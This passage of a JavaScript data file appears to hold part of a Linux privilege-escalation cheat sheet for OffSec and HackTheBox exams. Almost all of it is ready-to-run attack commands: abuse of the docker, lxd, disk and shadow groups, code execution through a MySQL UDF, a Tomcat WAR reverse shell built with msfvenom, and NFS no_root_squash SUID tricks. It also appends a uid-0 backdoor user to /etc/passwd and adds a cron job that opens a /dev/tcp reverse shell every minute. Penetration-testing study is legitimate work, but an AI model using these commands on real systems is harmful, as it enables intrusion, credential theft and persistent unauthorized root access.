find / -readable -type f -printf '%T+ %p\\n' 2>/dev/null | grep -Ev '\\.0000000000 |/(var|proc|run|sys|usr|boot)/' | sort -r

# 2. Writable files, newest first (system dirs excluded)
find / -writable -type f -printf '%T+ %p\\n' 2>/dev/null | grep -Ev '\\.0000000000 |/(var|proc|run|sys|usr|boot)/' | sort -r

# 3. Writable directories (max. 5 levels deep)
find / -type d -maxdepth 5 -writable 2>/dev/null

# 4. Writable files (max. 5 levels deep)
find / -type f -maxdepth 5 -writable 2>/dev/null

# 5. Last 10 created/modified directories in /etc
find /etc -type d -printf '%T+ %p\\n' 2>/dev/null | sort -r | head -10`,
                    code_language: synt_bash,
                },
            ]
    },
    {
        chapter: "8. Group membership",
        checks:
            [
                {
                    title: "Group membership enumeration",
                    description: "Check your groups - docker, lxd, disk, adm, shadow and video can lead to root.",
                    code: `# 1. Check your current groups
id
groups

# 2. Files owned by interesting groups
find / -group docker -ls 2>/dev/null
find / -group sudo -ls 2>/dev/null
find / -group admin -ls 2>/dev/null
find / -group adm -ls 2>/dev/null
find / -group shadow -ls 2>/dev/null
find / -group lxd -ls 2>/dev/null

# 3. Files owned by your groups
for group in $(groups); do echo "Files for group $group:"; find / -group $group 2>/dev/null | grep -v "^/proc\\|^/sys\\|^/run"; done

# 4. Executable files owned by your groups
for group in $(groups); do find / -type f -group $group -perm -u=x 2>/dev/null | grep -v "^/proc\\|^/sys"; done

# 5. Permissions of the account files
stat /etc/passwd /etc/shadow /etc/group
`,
                    code_language: synt_bash,
                },
                {
                    title: "Docker Group",
                    description: "docker group = root on the host via a container.",
                    code: `# 1. Mount the host / in a container and chroot into it
docker run -v /:/mnt -it alpine chroot /mnt sh
# Note: you are now root on the host filesystem

# 2. Alternative: privileged container in the host PID namespace
docker run -it --privileged --pid=host alpine nsenter -t 1 -m -u -n -i sh`,
                    code_language: synt_bash,
                },
                {
                    title: "LXD/LXC Group",
                    description: "lxd group = root on the host via a privileged container.",
                    code: `# 1. Attacker machine: build an Alpine image
git clone https://github.com/saghul/lxd-alpine-builder.git
cd lxd-alpine-builder
./build-alpine

# 2. Transfer alpine-*.tar.gz to the target
# 3. Target: start a privileged container with / at /mnt/root
lxc image import ./alpine-*.tar.gz --alias myimage
lxc init myimage privesc -c security.privileged=true
lxc config device add privesc mydevice disk source=/ path=/mnt/root recursive=true
lxc start privesc
lxc exec privesc /bin/sh
cd /mnt/root`,
                    code_language: synt_bash,
                },
                {
                    title: "Disk/DiskAdmin Group",
                    description: "disk group = raw disk access: read any file with debugfs.",
                    code: `# Reference:
# https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/interesting-groups-linux-pe/index.html?highlight=disk%20group#disk-group
                
# 1. List disks and partitions
df -h
lsblk
                
# 2. Open the partition holding '/' with debugfs
debugfs /dev/sda1

# 3. Browse and read any file inside debugfs
debugfs: cd /root
debugfs: ls
debugfs: cat /root/.ssh/id_rsa
debugfs: cat /etc/shadow`,
                    code_language: synt_bash,
                },
                {
                    title: "Video Group",
                    description: "video group = capture the screen via the framebuffer.",
                    code: `# 1. Dump the framebuffer (current screen content)
cat /dev/fb0 > /tmp/screen.raw

# 2. Open screen.raw in GIMP as raw image data (use the size from step 3)

# 3. Screen resolution
cat /sys/class/graphics/fb*/virtual_size`,
                    code_language: synt_bash,
                },
                {
                    title: "ADM Group",
                    description: "adm group = read logs, which may contain credentials.",
                    code: `# 1. Grep readable logs for credentials
find /var/log -type f -readable -exec grep -i -E "password|pass|pwd|user|login" {} \\;

# 2. Sudo activity in the auth log
grep -i "sudo" /var/log/auth.log`,
                    code_language: synt_bash,
                },
                {
                    title: "Shadow Group",
                    description: "shadow group = read /etc/shadow and crack the hashes.",
                    code: `# 1. Read the hashes and crack them offline
cat /etc/shadow

# 2. Generate an MD5-crypt hash for a password you choose
openssl passwd -1 -salt xyz newpassword

# 2a. If /etc/passwd is writable: add root user tempUserG (once)
grep -q '^tempUserG:' /etc/passwd || echo "tempUserG:$(openssl passwd -1 DiffPword951):0:0::/root:/bin/bash" >> /etc/passwd

# 3. Or add a user with that hash / replace root's hash`,
                    code_language: synt_bash,
                },
            ]
    },
    {
        chapter: "9. Services running as root (MySQL, Apache, Tomcat)",
        checks:
            [
                {
                    title: "MySQL Exploitation",
                    description: "MySQL running as root: execute commands via a UDF.",
                    code: `# 1. Check if MySQL runs as root
ps aux | grep mysql | grep root

# 2. Check MySQL version
mysql --version
mysqld --version

# 3. Connect (credentials from configs, or root without password)
mysql -u root -p

# 4. Attacker machine: compile the UDF library
git clone https://github.com/rapid7/metasploit-framework.git  
cp metasploit-framework/external/source/exploits/mysql_udf/mysql_udf.c .
gcc -g -shared -Wl,-soname,my_udf.so -o my_udf.so mysql_udf.c -fPIC

# 5. Transfer my_udf.so, load it as UDF and run a command as root
mysql> use mysql;
mysql> create table foo(line blob);
mysql> insert into foo values(load_file('/home/user/my_udf.so'));
mysql> select * from foo into dumpfile '/usr/lib/mysql/plugin/my_udf.so';
mysql> create function do_system returns integer soname 'my_udf.so';
mysql> select do_system('cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash');
mysql> exit

# 6. Start the root shell
/tmp/rootbash -p`,
                    code_language: synt_bash,
                },
                {
                    title: "Apache Exploitation",
                    description: "Check Apache config, modules and web files when it runs as root.",
                    code: `# 1. Check if Apache runs as root
ps aux | grep apache | grep root

# 2. Apache configuration (Debian / RHEL path)
cat /etc/apache2/apache2.conf
cat /etc/httpd/conf/httpd.conf

# 3. SUID files among the Apache modules
find /usr/lib/apache2 -perm -u+s 2>/dev/null
find /usr/lib/httpd -perm -u+s 2>/dev/null

# 4. Grep the web root for credentials
grep -r "password\\|user\\|pass" /var/www/ 2>/dev/null`,
                    code_language: synt_bash,
                },
                {
                    title: "Tomcat Manager Exploitation",
                    description: "Find Tomcat Manager credentials and deploy a WAR reverse shell.",
                    code: `# 1. Is the Tomcat Manager reachable locally?
curl -s http://localhost:8080/manager/html | grep "username"

# 2. Credentials in tomcat-users.xml
cat /etc/tomcat*/tomcat-users.xml
cat /usr/share/tomcat*/conf/tomcat-users.xml

# 3. Create a WAR reverse shell (start a listener first)
msfvenom -p java/jsp_shell_reverse_tcp LHOST={{LHOST}} LPORT={{LPORT}} -f war > shell.war

# 4. Deploy it with the found credentials
curl -v -u 'tomcat:password' -T shell.war 'http://localhost:8080/manager/text/deploy?path=/shell&update=true'

# 5. Trigger the shell
curl http://localhost:8080/shell/`,
                    code_language: synt_bash,
                },
            ]
    },
    {
        chapter: "10. Kernel exploits & NFS root squashing",
        checks:
            [
                {
                    title: "Kernel exploits",
                    description: "Find a kernel exploit and compile it for the target architecture.",
                    code: `# 1. Check for kernel exploits with lse.sh (results at the end)
./lse.sh

# 2. Compile statically on the attacker machine, then run on the target
# 2a. 32-bit target
i686-linux-gnu-gcc uncompiled.c -o exploit -w -Wno-error -Wno-implicit-function-declaration -Wno-int-conversion -static

# 2b. 64-bit target
gcc uncompiled.c -o exploit -w -Wno-error -Wno-implicit-function-declaration -Wno-int-conversion -static`,
                    code_language: synt_bash,
                },
                {
                    title: "NFS root squashing",
                    description: "Abuse an NFS share with no_root_squash to create root-owned SUID files.",
                    code: `# Background:
# - Root squashing maps a remote root user to 'nobody'
# - With no_root_squash, your root can create root-owned SUID files

# Reference: https://juggernaut-sec.com/nfs-no_root_squash/

# 1. Detection
# 1a. Attacker machine: list the exported shares
showmount -e <target_IP>

# 1b. Alternative: nmap
nmap -sV --script=nfs-showmount <target_IP>

# 1c. Target: read the exports file
cat /etc/exports

# 1d. Look for no_root_squash
grep -E "no_root_squash|no_all_squash" /etc/exports

# 2. Exploitation (share has no_root_squash)
# Example export: '/ *(rw,sync,insecure,no_root_squash,no_subtree_check)'

# --- START --- #
# 2a. Attacker machine (as root): mount the share
mkdir /tmp/nfs_mount
mount -t nfs <target_IP>:/shared/directory /tmp/nfs_mount
cd /tmp/nfs_mount

# OPTION 1: compile a SUID binary on the share
cat > root.c << EOF
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
int main() {
  setuid(0);
  setgid(0);
  system("/bin/bash -p");
  return 0;
}
EOF

gcc root.c -o root
chmod +s root

# Target: run it
/shared/directory/root
# --- END --- #

# --- START --- #
# OPTION 2: copy bash to the share with the SUID bit
cp /bin/bash /tmp/nfs_mount/bash
chmod +s /tmp/nfs_mount/bash

# Target: run it (-p keeps root)
/shared/directory/bash -p
# --- END --- #

# --- START --- #
# OPTION 3: passwd file with extra root user hacker:hacker
echo 'hacker:$1$hacker$TzyKlv0/R/c28R.GAeLw.1:0:0:Hacker:/root:/bin/bash' > /tmp/nfs_mount/passwd.new
cat /etc/passwd >> /tmp/nfs_mount/passwd.new
mv /tmp/nfs_mount/passwd.new /tmp/nfs_mount/passwd

# Target: replace /etc/passwd
cp /shared/directory/passwd /etc/passwd

# Then: su hacker (password: hacker)
# --- END --- #

# Note: 'not found' on an existing file = architecture mismatch (32 vs 64-bit)
`,
                    code_language: synt_bash,
                },
            ]
    },
    {
        chapter: "11. Flags & persistence",
        checks:
            [
                {
                    title: "Quick search flags",
                    description: "Find and print the OffSec and HTB flag files.",
                    code: `# 1. OffSec flags: local.txt and proof.txt
find / \\( -iname "local.txt" -o -iname "proof.txt" \\) -exec sh -c 'echo -e "\\n[+] $1"; cat "$1"' _ {} \\; 2>/dev/null

# 2. HTB flags: user.txt and root.txt
find / \\( -iname "user.txt" -o -iname "root.txt" \\) -exec sh -c 'echo -e "\\n[+] $1"; cat "$1"' _ {} \\; 2>/dev/null`,
                    code_language: synt_bash,
                },
                {
                    title: "Persistence",
                    description: "Keep root access (backdoor user, reverse shell cron) - remove afterwards.",
                    code: `# 1. Add root user tempUserG:DiffPword951 (once) - remove afterwards
grep -q '^tempUserG:' /etc/passwd || echo "tempUserG:$(openssl passwd -1 DiffPword951):0:0::/root:/bin/bash" >> /etc/passwd

# 2. Cron job: reverse shell every minute
(crontab -l 2>/dev/null | grep -Fv "/dev/tcp/{{LHOST}}/{{LPORT}}"; echo "*/1 * * * * /bin/bash -c '/bin/bash -i >& /dev/tcp/{{LHOST}}/{{LPORT}} 0>&1'") | crontab -

# 3. Remove the cron job (clean-up)
crontab -l 2>/dev/null | grep -Fv "/dev/tcp/{{LHOST}}/{{LPORT}}" | crontab -`,
                    code_language: synt_bash,
                }
            ]
    },
]

// {
//     title: "",
//     description: "",
//     code: ``,
//     code_language: synt_bash,
// },